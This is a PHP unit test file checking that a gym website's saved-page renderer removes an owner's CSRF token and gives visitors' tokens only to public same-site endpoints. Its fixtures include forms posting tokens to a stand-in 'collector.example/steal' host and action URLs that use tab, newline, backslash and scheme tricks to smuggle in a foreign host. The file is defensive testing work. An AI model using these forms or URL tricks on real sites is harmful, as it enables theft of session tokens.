<?php

namespace Tests\Unit;

use App\Models\Gym;
use App\Support\Website\WebsiteFullPageOverrideRenderer;
use Tests\TestCase;

class WebsiteSavedPageCsrfTokenTest extends TestCase
{
    private const OWNER_TOKEN = 'ownerSessionToken0123456789abcdefghijklmn';

    public function test_saved_page_forms_carry_the_visitors_token_and_never_the_owners(): void
    {
        $this->app['session']->start();
        $visitorToken = csrf_token();
        $this->assertNotSame(self::OWNER_TOKEN, $visitorToken);

        $gym = new Gym(['settings' => ['website' => ['page_overrides' => ['contact' => [
            'enabled' => true,
            'html' => '<!DOCTYPE html><html><head><title>Contact</title></head><body>'
                .'<form method="POST" action="/en/contact/enquiry" id="enquiry"><input type="hidden" name="_token" value="'.self::OWNER_TOKEN.'" autocomplete="off"><input name="full_name"><button type="submit">Send</button></form>'
                .'<form method="POST" action="http://contactgym.gyms.software/en/contact/enquiry" id="absolute"><input type="hidden" value="'.self::OWNER_TOKEN.'" name="_token"></form>'
                .'<form method="POST" action="https://collector.example/steal" id="external"><input type="hidden" name="_token" value="'.self::OWNER_TOKEN.'"></form>'
                .'<form method="POST" action="//collector.example/steal" id="protocol-relative"><input type="hidden" name="_token" value="'.self::OWNER_TOKEN.'"></form>'
                .'<input type="hidden" name="_token" value="'.self::OWNER_TOKEN.'" id="loose">'
                .'</body></html>',
        ]]]]]);

        $this->app['request']->headers->set('HOST', 'contactgym.gyms.software');
        $html = app(WebsiteFullPageOverrideRenderer::class)->responseFor($gym, 'contact')->getContent();

        // The owner's session token must never reach a public page.
        $this->assertStringNotContainsString(self::OWNER_TOKEN, $html);
        // Forms that post back to this site get the visitor's own token, so the enquiry is accepted.
        $this->assertSame($visitorToken, $this->tokenIn($html, 'enquiry'));
        $this->assertSame($visitorToken, $this->tokenIn($html, 'absolute'));
        // Forms that post somewhere else must not receive the visitor's token either.
        $this->assertSame('', $this->tokenIn($html, 'external'));
        $this->assertSame('', $this->tokenIn($html, 'protocol-relative'));
    }

    /**
     * Owners can write any form. A same-host rule alone would hand a signed-in
     * visitor's valid token to a staff action behind a harmless-looking button,
     * so only our public endpoints get it.
     */
    public function test_only_public_endpoints_get_the_visitors_token(): void
    {
        $this->app['session']->start();
        $visitorToken = csrf_token();

        $forms = [
            'enquiry' => '/en/contact/enquiry',
            'unprefixed-enquiry' => '/contact/enquiry',
            'language' => '/locale',
            'logout' => '/logout',
            'staff-delete' => '/members/1/delete',
            'absolute-staff' => 'http://contactgym.gyms.software/members/1/delete',
            'relative' => 'enquiry',
            'tab-host' => '/&#9;/collector.example/contact/enquiry',
            'newline-host' => '/&#10;/collector.example/contact/enquiry',
            'carriage-host' => '/&#13;/collector.example/contact/enquiry',
            'backslash-host' => '/\\collector.example/contact/enquiry',
            'scheme-no-slashes' => 'https:/collector.example/contact/enquiry',
            'other-port' => 'http://contactgym.gyms.software:8443/en/contact/enquiry',
        ];

        $html = '<!DOCTYPE html><html><head><title>Contact</title></head><body>';
        foreach ($forms as $id => $action) {
            $html .= '<form method="POST" action="'.$action.'" id="'.$id.'"><input type="hidden" name="_token" value="'.self::OWNER_TOKEN.'"></form>';
        }
        $html .= '<form method="POST" id="no-action"><input type="hidden" name="_token" value="'.self::OWNER_TOKEN.'"></form>';
        $html .= '</body></html>';

        $gym = new Gym(['settings' => ['website' => ['page_overrides' => ['contact' => ['enabled' => true, 'html' => $html]]]]]);

        $this->app['request']->headers->set('HOST', 'contactgym.gyms.software');
        $rendered = app(WebsiteFullPageOverrideRenderer::class)->responseFor($gym, 'contact')->getContent();

        $this->assertStringNotContainsString(self::OWNER_TOKEN, $rendered);
        foreach (['enquiry', 'unprefixed-enquiry', 'language'] as $id) {
            $this->assertSame($visitorToken, $this->tokenIn($rendered, $id), "#{$id} should carry the visitor's token");
        }
        foreach (['logout', 'staff-delete', 'absolute-staff', 'relative', 'tab-host', 'newline-host', 'carriage-host', 'backslash-host', 'scheme-no-slashes', 'other-port', 'no-action'] as $id) {
            $this->assertSame('', $this->tokenIn($rendered, $id), "#{$id} must not carry the visitor's token");
        }
    }

    private function tokenIn(string $html, string $formId): ?string
    {
        $document = new \DOMDocument;
        $previous = libxml_use_internal_errors(true);
        $document->loadHTML($html);
        libxml_use_internal_errors($previous);

        $form = $document->getElementById($formId);
        $this->assertNotNull($form, "Form #{$formId} is missing");

        foreach ($form->getElementsByTagName('input') as $input) {
            if ($input->getAttribute('name') === '_token') {
                return $input->getAttribute('value');
            }
        }

        return null;
    }
}
